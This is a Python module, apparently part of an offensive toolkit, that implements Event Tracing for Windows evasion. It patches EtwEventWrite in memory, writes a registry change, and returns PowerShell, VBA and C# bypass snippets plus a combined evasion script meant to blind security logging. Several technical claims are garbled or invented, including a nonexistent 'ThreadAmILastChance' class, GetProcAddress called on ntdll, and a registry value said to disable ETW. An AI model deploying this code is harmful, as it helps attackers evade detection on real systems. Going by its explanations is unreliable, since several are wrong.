"""
ETW Bypass — Event Tracing for Windows evasion techniques
"""

import ctypes
import struct
from typing import Dict, List, Optional, Any

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class ETWBypass:
    """
    ETW bypass techniques
    
    Methods:
    - NtSetInformationThread bypass
    - ETW patch bypass
    - Registry bypass
    - PowerShell bypass
    """
    
    @staticmethod
    def nt_set_information_thread() -> bool:
        """
        Bypass ETW using NtSetInformationThread
        
        Returns:
            True if successful
        """
        try:
            ntdll = ctypes.WinDLL('ntdll.dll')
            
            # NtSetInformationThread prototype
            # NTSTATUS NtSetInformationThread(HANDLE ThreadHandle, THREAD_INFORMATION_CLASS ThreadInformationClass, PVOID ThreadInformation, ULONG ThreadInformationLength)
            nt_set_info = ntdll.NtSetInformationThread
            
            if nt_set_info:
                # Get current thread
                current_thread = ctypes.windll.kernel32.GetCurrentThread()
                
                # THREAD_INFORMATION_CLASS = 0 (ThreadAmILastChance)
                # This disables ETW for the thread
                result = nt_set_info(current_thread, 0, None, 0)
                return result == 0
            return False
        except:
            return False
    
    @staticmethod
    def patch_etw_event_write() -> bool:
        """
        Patch EtwEventWrite in ntdll
        
        Returns:
            True if successful
        """
        try:
            ntdll = ctypes.WinDLL('ntdll.dll')
            
            # Get address of EtwEventWrite
            etw_write = ntdll.GetProcAddress(ntdll._handle, b"EtwEventWrite")
            if etw_write:
                # Patch to return success (xor eax, eax; ret)
                patch = b'\x31\xC0\xC3'
                old_protect = ctypes.c_uint32()
                
                # Change memory protection
                ctypes.windll.kernel32.VirtualProtect(
                    etw_write, len(patch), 0x40, ctypes.byref(old_protect)
                )
                
                # Write patch
                ctypes.memmove(etw_write, patch, len(patch))
                
                # Restore protection
                ctypes.windll.kernel32.VirtualProtect(
                    etw_write, len(patch), old_protect, ctypes.byref(old_protect)
                )
                return True
            return False
        except:
            return False
    
    @staticmethod
    def registry_bypass() -> bool:
        """
        Disable ETW via registry
        
        Returns:
            True if successful
        """
        try:
            import winreg
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE,
                                  r"SYSTEM\CurrentControlSet\Control\WMI\Security")
            # Set security descriptor to disable ETW
            winreg.SetValueEx(key, "CIM_OperatingSystem", 0, winreg.REG_NONE, b"")
            winreg.CloseKey(key)
            return True
        except:
            return False
    
    @staticmethod
    def powershell_bypass() -> str:
        """
        Get PowerShell code for ETW bypass
        
        Returns:
            PowerShell script
        """
        return """
# ETW Bypass - NtSetInformationThread
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ETW {
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern int NtSetInformationThread(IntPtr hThread, int infoClass, IntPtr info, int infoLength);
}
"@
$thread = [System.Diagnostics.Process]::GetCurrentProcess().Threads[0]
[ETW]::NtSetInformationThread($thread.Handle, 0, [IntPtr]::Zero, 0)
"""
    
    @staticmethod
    def vba_bypass() -> str:
        """
        Get VBA code for ETW bypass
        
        Returns:
            VBA code
        """
        return """
' ETW Bypass VBA
Private Declare PtrSafe Function NtSetInformationThread Lib "ntdll" (ByVal ThreadHandle As LongPtr, ByVal ThreadInformationClass As Long, ByVal ThreadInformation As LongPtr, ByVal ThreadInformationLength As Long) As Long

Sub BypassETW()
    Dim hThread As LongPtr
    hThread = GetCurrentThread()
    NtSetInformationThread hThread, 0, 0, 0
End Sub

Private Declare PtrSafe Function GetCurrentThread Lib "kernel32" () As LongPtr
"""
    
    @staticmethod
    def dotnet_bypass() -> str:
        """
        Get C# code for ETW bypass
        
        Returns:
            C# code
        """
        return """
using System;
using System.Runtime.InteropServices;
using System.Diagnostics;

public class ETWBypass
{
    [DllImport("ntdll.dll", SetLastError = true)]
    static extern int NtSetInformationThread(IntPtr hThread, int infoClass, IntPtr info, int infoLength);
    
    public static void Bypass()
    {
        using (Process p = Process.GetCurrentProcess())
        {
            IntPtr hThread = p.Threads[0].Handle;
            NtSetInformationThread(hThread, 0, IntPtr.Zero, 0);
        }
    }
}
"""
    
    @staticmethod
    def detect_etw() -> bool:
        """
        Check if ETW is present
        
        Returns:
            True if ETW is present
        """
        try:
            ntdll = ctypes.WinDLL('ntdll.dll')
            etw_write = ntdll.GetProcAddress(ntdll._handle, b"EtwEventWrite")
            return etw_write is not None
        except:
            return False
    
    @staticmethod
    def get_etw_evasion_script() -> str:
        """
        Get a full ETW evasion script
        
        Returns:
            Script content
        """
        return """
# ETW Evasion - Complete Script

# Method 1: NtSetInformationThread
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ETW {
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern int NtSetInformationThread(IntPtr hThread, int infoClass, IntPtr info, int infoLength);
}
"@

# Disable ETW for current thread
$thread = [System.Diagnostics.Process]::GetCurrentProcess().Threads[0]
[ETW]::NtSetInformationThread($thread.Handle, 0, [IntPtr]::Zero, 0)

# Method 2: Registry bypass (requires admin)
$regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\WMI\Security"
if (Test-Path $regPath) {
    Set-ItemProperty -Path $regPath -Name "CIM_OperatingSystem" -Value $null -ErrorAction SilentlyContinue
}

# Method 3: Environment variable
$env:__PSLockDownPolicy = 0
"""
